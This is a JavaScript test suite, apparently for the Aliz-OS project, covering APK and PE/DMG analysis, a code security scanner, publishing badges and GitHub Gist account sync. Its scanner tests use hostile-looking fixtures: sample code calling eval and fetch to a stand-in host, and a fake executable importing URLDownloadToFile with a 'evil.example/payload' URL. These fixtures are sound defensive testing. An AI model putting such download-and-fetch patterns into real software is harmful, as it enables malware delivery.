    { name: 'assets/www/logo.png', data: new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0xff, 0xfe]) } // binaire -> ignoré
  ]);
  const rep = await apk.parseApk(hybrid);
  assert.equal(rep.isApk, true);
  assert.equal(rep.type, 'hybrid-web');
  assert.equal(rep.package, 'com.example.monapp');
  assert.ok(rep.permissions.includes('android.permission.INTERNET'));
  assert.ok(rep.permissions.includes('android.permission.READ_CONTACTS'), 'permission lue en UTF-16LE');
  assert.equal(rep.permAnalysis.level, 'warning', 'READ_CONTACTS = high -> warning');
  assert.ok(rep.webFiles.length === 3, '3 fichiers texte extraits (png ignoré)');
  assert.ok(rep.indexHtml.includes('Mon App Hybride'));

  // APK natif (pas de www)
  const native = buildZip([
    { name: 'AndroidManifest.xml', data: u16le('android.permission.SEND_SMS\u0000com.evil.app\u00002.0') },
    { name: 'classes.dex', data: enc('dex Lcom/evil/app/;') }
  ]);
  const rep2 = await apk.parseApk(native);
  assert.equal(rep2.type, 'android-native');
  assert.equal(rep2.webRoot, null);
  assert.ok(rep2.permAnalysis.findings.some((f) => f.severity === 'critical' && /SMS/.test(f.msg)));
  assert.equal(rep2.permAnalysis.level, 'danger');

  // ZIP invalide
  await assert.rejects(() => apk.parseApk(new Uint8Array([1, 2, 3])), /ZIP/);

  // wrapper généré
  const code = apk.buildHybridAppCode('user-test-abc');
  assert.ok(code.includes('export function mount'));
  assert.ok(code.includes('/Applications/user-test-abc/www'));
  assert.ok(code.includes('sandbox'));
  const mod = await import('data:text/javascript;charset=utf-8,' + encodeURIComponent(code));
  assert.equal(typeof mod.mount, 'function', 'le wrapper compile');
});

test('security+publisher : badge « ✅ vérifié par Aliz-OS » quand l’audit est impeccable', () => {
  assert.equal(security.isVerifiedScan(security.scanAppCode('export function mount(b,w){ b.innerHTML = "<p>ok</p>"; }')), true);
  assert.equal(security.isVerifiedScan(security.scanAppCode('export function mount(b,w){ document.cookie; } // medium -> score 88')), false, 'signalement medium -> pas vérifié');
  assert.equal(security.isVerifiedScan(security.scanAppCode('export function mount(b,w){ eval("x".repeat(40)); }')), false);

  const root = createRoot();
  const code = 'export function mount(body, winCtx) { body.textContent = "ok"; }';
  const app = publisher.publishApp(root, { name: 'App Propre', code, scan: security.scanAppCode(code) });
  assert.ok(app.verified, 'badge vérifié à la publication (scan propre)');
  assert.equal(app.verified.score, 100);
  assert.equal(publisher.findPublished(root, app.id).verified.score, 100, 'persisté');
  const def = publisher.allApps(root, APPS2).find((a) => a.id === app.id);
  assert.equal(def.verified.score, 100, 'propagé au catalogue');
  assert.equal(storeMeta.metaFor(app.id, publisher.allApps(root, APPS2)).security.verified.score, 100);

  // app dangereuse -> pas de badge
  const evil = publisher.publishApp(root, { name: 'Evil', code: 'export function mount(b,w){ eval("x".repeat(40)); fetch("http://e.example"); }' });
  assert.equal(evil.verified, null);

  // re-audit manuel : updatePublishedApp recalcule le badge
  const upd = publisher.updatePublishedApp(root, evil.id, { code, scan: security.scanAppCode(code) });
  assert.ok(upd.verified, 're-audit réussi -> badge attribué');
  const upd2 = publisher.updatePublishedApp(root, evil.id, { scan: security.scanAppCode('export function mount(b,w){ eval("x".repeat(40)); }') });
  assert.equal(upd2.verified, null, 're-audit raté -> badge retiré');

  // sanitizeVerified
  assert.equal(security.sanitizeVerified(null), null);
  assert.deepEqual(security.sanitizeVerified({ score: 999, at: '2026-12-03' }), { score: 100, at: '2026-12-03' });
});

// ---- v1.12.0 : support long — compatibilité Android 7 (API 24) → dernière version ----
function buildAxmlUsesSdk(minSdk, targetSdk) {
  const strings = ['uses-sdk', 'minSdkVersion', 'targetSdkVersion'];
  const count = strings.length;
  const encStrs = strings.map((s) => {
    const b = new Uint8Array(2 + s.length * 2 + 2);
    const dv = new DataView(b.buffer);
    dv.setUint16(0, s.length, true);
    for (let i = 0; i < s.length; i++) dv.setUint16(2 + i * 2, s.charCodeAt(i), true);
    return b;
  });
  const headerSize = 28;
  const poolSize = headerSize + count * 4 + encStrs.reduce((s, b) => s + b.length, 0);
  const pool = new Uint8Array(poolSize);
  const pdv = new DataView(pool.buffer);
  pdv.setUint16(0, 0x0001, true); pdv.setUint16(2, headerSize, true); pdv.setUint32(4, poolSize, true);
  pdv.setUint32(8, count, true); pdv.setUint32(12, 0, true); pdv.setUint32(16, 0, true);
  pdv.setUint32(20, headerSize + count * 4, true); pdv.setUint32(24, 0, true);
  let o = headerSize;
  
  // offsets relatifs à stringsStart
  let rel = 0;
  encStrs.forEach((b, i) => { pdv.setUint32(headerSize + i * 4, rel, true); rel += b.length; });
  o = headerSize + count * 4;
  for (const b of encStrs) { pool.set(b, o); o += b.length; }

  const attrCount = 2;
  const seSize = 16 + 20 + attrCount * 20; // attribut AXML = 20 octets
  const se = new Uint8Array(seSize);
  const sdv = new DataView(se.buffer);
  sdv.setUint16(0, 0x0102, true); sdv.setUint16(2, 16, true); sdv.setUint32(4, seSize, true);
  sdv.setUint32(8, 1, true); sdv.setUint32(12, 0xffffffff, true);
  sdv.setUint32(16, 0xffffffff, true); sdv.setUint32(20, 0, true); // name = "uses-sdk"
  sdv.setUint16(24, 20, true); sdv.setUint16(26, 20, true); sdv.setUint16(28, attrCount, true);
  const attrs = [
    { nameIdx: 1, data: minSdk },
    { nameIdx: 2, data: targetSdk }
  ];
  attrs.forEach((a, i) => {
    const base = 16 + 20 + i * 20;
    sdv.setUint32(base + 0, 0xffffffff, true);
    sdv.setUint32(base + 4, a.nameIdx, true);
    sdv.setUint32(base + 8, 0xffffffff, true);
    sdv.setUint16(base + 12, 8, true);
    se[base + 14] = 0;
    se[base + 15] = 0x10; // INT_DEC
    sdv.setUint32(base + 16, a.data, true);
  });

  const total = 8 + poolSize + seSize;
  const file = new Uint8Array(total);
  const fdv = new DataView(file.buffer);
  fdv.setUint16(0, 0x0003, true); fdv.setUint16(2, 8, true); fdv.setUint32(4, total, true);
  file.set(pool, 8);
  file.set(se, 8 + poolSize);
  return file;
}

test('apk v1.12.0 : parseUsesSdk (AXML binaire) + compatibilité Android 7 → dernière version', () => {
  const axml = buildAxmlUsesSdk(24, 35);
  const sdk = apk.parseUsesSdk(axml);
  assert.equal(sdk.minSdk, 24, 'minSdkVersion lu dans le binaire');
  assert.equal(sdk.targetSdk, 35, 'targetSdkVersion lu');

  const axmlOld = buildAxmlUsesSdk(21, 22);
  const sdkOld = apk.parseUsesSdk(axmlOld);
  assert.equal(sdkOld.minSdk, 21);

  // pas un AXML -> nulls sans crash
  assert.deepEqual(apk.parseUsesSdk(new TextEncoder().encode('hello world, pas du binaire')), { minSdk: null, targetSdk: null });

  // table API + rapport de compatibilité
  assert.equal(apk.apiLabel(24), 'Android 7.0 Nougat (API 24)');
  assert.equal(apk.apiLabel(35), 'Android 15 (API 35)');
  assert.ok(/récent/.test(apk.apiLabel(99)));
  const c1 = apk.compatReport(24, 35);
  assert.equal(c1.supported, true);
  assert.ok(/Android 7/.test(c1.verdict) && /Android 16/.test(c1.verdict), 'plage Android 7 → 16 affichée');
  const c2 = apk.compatReport(21, 22);
  assert.equal(c2.supported, false, 'pré-Android 7 = non supporté (très ancien)');
  assert.ok(/très ancien/.test(c2.verdict));
  const c3 = apk.compatReport(null, null);
  assert.equal(c3.supported, true, 'sans manifeste SDK -> supporté par défaut');
  assert.equal(apk.SUPPORTED_MIN_API, 24);
  assert.ok(apk.LATEST_KNOWN_API >= 35);
});

// ---- v1.13.0 : analyse de binaires .exe/.dmg (jamais exécutés) + mention « Android 7 minimum supporté » ----
import * as binfmt from '../src/core/binfmt.js';

function buildFakePe() {
  const b = new Uint8Array(0x280);
  const dv = new DataView(b.buffer);
  b[0] = 0x4d; b[1] = 0x5a; // MZ
  dv.setUint32(0x3c, 0x40, true); // e_lfanew
  dv.setUint32(0x40, 0x00004550, true); // PE\0\0
  dv.setUint16(0x44, 0x8664, true); // machine x64
  dv.setUint16(0x46, 1, true); // 1 section
  dv.setUint16(0x54, 0xf0, true); // optSize
  dv.setUint16(0x56, 0x2022, true); // characteristics
  const opt = 0x58;
  dv.setUint16(opt, 0x20b, true); // PE32+
  dv.setUint16(opt + 68, 2, true); // subsystem GUI
  dv.setUint32(opt + 108, 16, true); // numDirs
  const dirs = opt + 112;
  dv.setUint32(dirs + 8, 0x1000, true); // import dir RVA
  dv.setUint32(dirs + 12, 40, true);
  const sec = opt + 0xf0; // 0x148
  b.set(new TextEncoder().encode('.text'), sec);
  dv.setUint32(sec + 8, 0x200, true); dv.setUint32(sec + 12, 0x1000, true);
  dv.setUint32(sec + 16, 0x200, true); dv.setUint32(sec + 20, 0x200, true);
  // import descriptor @0x200 (rva 0x1000)
  dv.setUint32(0x200 + 12, 0x1020, true); // name rva
  dv.setUint32(0x200 + 16, 0x1040, true); // first thunk
  b.set(new TextEncoder().encode('WININET.dll\0'), 0x220);
  dv.setUint32(0x240, 0x1060, true); dv.setUint32(0x244, 0, true); // thunk u64 = 0x1060
  b.set(new TextEncoder().encode('\0\0URLDownloadToFile\0'), 0x260);
  b.set(new TextEncoder().encode('http://evil.example/payload'), 0x100); // URL en clair (dans l'overlay-ish)
  return b;
}

test('binfmt : detectFormat + analyzePe (arch, DLL réseau, API dangereuse, score)', () => {
  const pe = buildFakePe();
  assert.equal(binfmt.detectFormat('prog.exe', pe), 'pe');
  assert.equal(binfmt.detectFormat('x.bin', pe), 'pe', 'détection par magic MZ');
  const r = binfmt.analyzePe(pe);
  assert.equal(r.arch, 'x64 (64 bits)');
  assert.equal(r.subsystem, 'GUI (fenêtré)');
  assert.ok(r.dlls.includes('wininet.dll'), 'DLL réseau détectée');
  assert.ok(r.imports.includes('URLDownloadToFile'), 'API dangereuse détectée');
  assert.ok(r.findings.some((f) => f.severity === 'high' && /réseau/.test(f.msg)));
  assert.ok(r.findings.some((f) => /URL intégrées/.test(f.msg) && /evil\.example/.test(f.msg)));
  assert.ok(r.score < 50, 'score fortement pénalisé (2 high + medium)');
  assert.equal(r.level, 'danger', '2 signalements high -> danger');
  const rep = binfmt.analyzeBinary('prog.exe', pe);
  assert.equal(rep.runnable, false);
  assert.ok(/Non exécutable/.test(rep.verdict));
});

test('binfmt : analyzeDmg (trailer koly, plist, Mach-O) + formats divers', () => {
  const plist = '<?xml version="1.0"?><plist><dict><key>CFBundleName</key><string>MonAppMac</string><key>CFBundleIdentifier</key><string>com.demo.monappmac</string></dict></plist>';
  const content = new TextEncoder().encode('data du dmg... ' + plist + ' ...');
  const macho = new Uint8Array([0xcf, 0xfa, 0xed, 0xfe, 1, 2, 3, 4]); // Mach-O 64
  const trailer = new Uint8Array(512);
  trailer.set(new TextEncoder().encode('koly'), 0);
  const dmg = new Uint8Array(content.length + macho.length + 512);
  dmg.set(content, 0); dmg.set(macho, content.length); dmg.set(trailer, content.length + macho.length);
  assert.equal(binfmt.detectFormat('app.dmg', dmg), 'dmg');
  assert.equal(binfmt.detectFormat('x.bin', dmg), 'dmg', 'détection par trailer koly');
  const r = binfmt.analyzeDmg(dmg, 'app.dmg');
  assert.equal(r.hasKoly, true);
  assert.equal(r.name, 'MonAppMac');
  assert.equal(r.machoCount, 1);
  assert.ok(r.findings.some((f) => /Mach-O/.test(f.msg)));
  assert.equal(r.level, 'warning', '1 seul high (Mach-O) -> score 75 -> warning');
  // autres formats
  assert.equal(binfmt.detectFormat('a.msi', new Uint8Array([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1])), 'msi');
  assert.equal(binfmt.detectFormat('a', new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 2])), 'elf');
  assert.equal(binfmt.detectFormat('classes.dex', new TextEncoder().encode('dex\n035\0')), 'dex');
  const rep = binfmt.analyzeBinary('a.msi', new Uint8Array([0xd0, 0xcf, 0x11, 0xe0])).runnable;
  assert.equal(rep, false);
});

test('apk : mention explicite « Minimum supporté : Android 7 (API 24) »', () => {
  const c = apk.compatReport(24, 35);
  assert.ok(/Minimum supporté : Android 7 \(API 24\)/.test(c.minSupportedText));
  assert.ok(/Android 7/.test(c.rangeText) && /Android 16/.test(c.rangeText));
});

// ---- v1.14.0 : onglet « Importer » avec galerie de formats + tests intégrés ----
import * as samples from '../src/core/samples.js';

test('samples : galerie IMPORT_FORMATS + runImportTest sur chaque exemple intégré', async () => {
  assert.ok(samples.IMPORT_FORMATS.length >= 6, 'au moins 6 formats documentés');
  const ids = samples.IMPORT_FORMATS.map((f) => f.testId);
  for (const id of ['alizapp', 'apk-hybrid', 'apk-native', 'exe', 'dmg', 'msi']) assert.ok(ids.includes(id), `format ${id} présent`);
  for (const fmt of samples.IMPORT_FORMATS) {
    assert.ok(fmt.desc && fmt.result && fmt.icon && fmt.ext, `métadonnées complètes pour ${fmt.id}`);
    const r = await samples.runImportTest(fmt.testId);
    assert.ok(r.ok, `test intégré ${fmt.testId} OK : ${r.summary}`);
    assert.ok(typeof r.ms === 'number');
  }
  // détails clés
  const hybrid = await samples.runImportTest('apk-hybrid');
  assert.ok(/hybrid-web/.test(hybrid.summary) && /fichiers web extraits/.test(hybrid.summary));
  assert.ok(/Android 7 \(API 24\)/.test(hybrid.summary), 'mention Android 7 minimum dans le test APK');
  const natif = await samples.runImportTest('apk-native');
  assert.ok(/android-native/.test(natif.summary) && /très ancien/.test(natif.summary), 'vieux APK natif signalé');
  const exe = await samples.runImportTest('exe');
  assert.ok(/x64/.test(exe.summary) && /non exécutable/.test(exe.summary));
  // buildZipStored : le zip fabriqué est relisable par parseZip
  const z = apk.buildZipStored([{ name: 'a.txt', data: 'hello zip' }]);
  const entries = apk.parseZip(z);
  assert.equal(entries[0].name, 'a.txt');
  const data = await apk.extractEntry(z, entries[0]);
  assert.equal(new TextDecoder().decode(data), 'hello zip');
});

// ---- v1.15.0 : système de comptes (localStorage + PIN + synchro Gist GitHub) ----
const __lsStore = new Map();
globalThis.localStorage = {
  getItem: (k) => (__lsStore.has(k) ? __lsStore.get(k) : null),
  setItem: (k, v) => { __lsStore.set(k, String(v)); },
  removeItem: (k) => { __lsStore.delete(k); }
};
import * as accounts from '../src/core/accounts.js';

test('accounts : comptes locaux, PIN, slots de sauvegarde, compte courant', () => {
  __lsStore.clear();
  assert.deepEqual(accounts.listAccounts(), []);
  assert.throws(() => accounts.createAccount(''), /nom/i);
  assert.throws(() => accounts.createAccount('X', '12'), /PIN/i);
  const a = accounts.createAccount('Alice', '1234');
  assert.ok(a.id.startsWith('acc-'));
  assert.equal(a.hasPin, true);
  assert.ok(accounts.verifyAccountPin(a, '1234'));
  assert.ok(!accounts.verifyAccountPin(a, '0000'));
  const b = accounts.createAccount('Bob'); // sans PIN
  assert.equal(b.hasPin, false);
  assert.ok(accounts.verifyAccountPin(b, ''));
  assert.equal(accounts.listAccounts().length, 2);
  // slots
  assert.equal(accounts.hasSlot(a.id), false);
  assert.equal(accounts.saveSlot('acc-inconnu', '{}'), false);
  assert.ok(accounts.saveSlot(a.id, '{"x":1}'));
  assert.ok(accounts.hasSlot(a.id));
  assert.equal(accounts.loadSlot(a.id), '{"x":1}');
  // compte courant
  assert.equal(accounts.getCurrentAccountId(), null);
  assert.equal(accounts.setCurrentAccount('acc-inconnu'), false);
  assert.ok(accounts.setCurrentAccount(a.id));
  assert.equal(accounts.getCurrentAccountId(), a.id);
  assert.equal(accounts.getCurrentAccount().name, 'Alice');
  // delete : nettoie slot + courant
  accounts.deleteAccount(a.id);
  assert.equal(accounts.getCurrentAccountId(), null);
  assert.equal(accounts.hasSlot(a.id), false);
  assert.equal(accounts.listAccounts().length, 1);
  // sanitize
  assert.equal(accounts.sanitizeAccount(null), null);
  assert.equal(accounts.sanitizeAccount({ id: 'x', name: '' }), null);
  assert.equal(accounts.sanitizeAccount({ id: 'acc-abcdef', name: 'A' }).name, 'A');
});

test('accounts : token GitHub + gist push/pull/find avec fetch mocké', async () => {
  assert.ok(accounts.isTokenShapeValid('ghp_' + 'a'.repeat(36)));
  assert.ok(accounts.isTokenShapeValid('github_pat_' + 'a'.repeat(30)));
  assert.ok(!accounts.isTokenShapeValid('hello'));
  await assert.rejects(() => accounts.gistPush('bad-token', '{}', null, async () => { throw new Error('ne doit pas être appelé'); }), /token invalide/i);

  const calls = [];
  const mockFetch = async (url, opts = {}) => {
    calls.push({ url, method: opts.method || 'GET', body: opts.body, auth: opts.headers && opts.headers.Authorization });
    if (url.includes('/gists') && !url.includes('/gists/') && (!opts.method || opts.method === 'GET')) {
      return { ok: true, status: 200, json: async () => [{ id: 'gist123', description: 'Aliz-OS — sauvegarde de compte (privée)', updated_at: '2026-12-04', html_url: 'https://gist.github.com/gist123', files: { 'alizeos.json': { content: '{}' } } }] };
    }
    if (url.includes('/gists') && !url.includes('/gists/') && opts.method === 'POST') {
      const body = JSON.parse(opts.body);
      return { ok: true, status: 201, json: async () => ({ id: 'gistNew', html_url: 'https://gist.github.com/gistNew', updated_at: '2026-12-04', ...body }) };
    }
    if (url.includes('/gists/gist123') && opts.method === 'PATCH') {
      return { ok: true, status: 200, json: async () => ({ id: 'gist123', html_url: 'https://gist.github.com/gist123', updated_at: '2026-12-05' }) };
    }
    if (url.includes('/gists/gist123')) {
      return { ok: true, status: 200, json: async () => ({ id: 'gist123', updated_at: '2026-12-04', html_url: 'u', files: { 'alizeos.json': { content: '{"app":"alizeos"}' } } }) };
    }
    return { ok: false, status: 404, json: async () => ({ message: 'Not Found' }) };
  };
  const token = 'ghp_' + 'a'.repeat(36);

  const found = await accounts.gistFind(token, mockFetch);
  assert.equal(found.id, 'gist123');
  assert.ok(calls[0].auth.includes(token));

  const pushed = await accounts.gistPush(token, '{"v":1}', null, mockFetch);
  assert.equal(pushed.id, 'gistNew');
  const post = calls.find((c) => c.method === 'POST');
  const postBody = JSON.parse(post.body);
  assert.equal(postBody.public, false, 'gist privé');
  assert.ok(postBody.files['alizeos.json'].content.includes('"v":1'));
  assert.ok(postBody.description.includes('Aliz-OS'));

  const upd = await accounts.gistPush(token, '{"v":2}', 'gist123', mockFetch);
  assert.equal(upd.id, 'gist123');
  assert.ok(calls.some((c) => c.method === 'PATCH' && c.url.includes('gist123')));

  const pulled = await accounts.gistPull(token, 'gist123', mockFetch);
  assert.equal(pulled.json, '{"app":"alizeos"}');

  // 401 -> message clair
  const mock401 = async () => ({ ok: false, status: 401, json: async () => ({ message: 'Bad credentials' }) });
  await assert.rejects(() => accounts.gistPull(token, 'gist123', mock401), /401|invalide/i);

  // token persistant
  accounts.saveGhToken(token);
  assert.equal(accounts.loadGhToken(), token);
  accounts.clearGhToken();
  assert.equal(accounts.loadGhToken(), '');
});
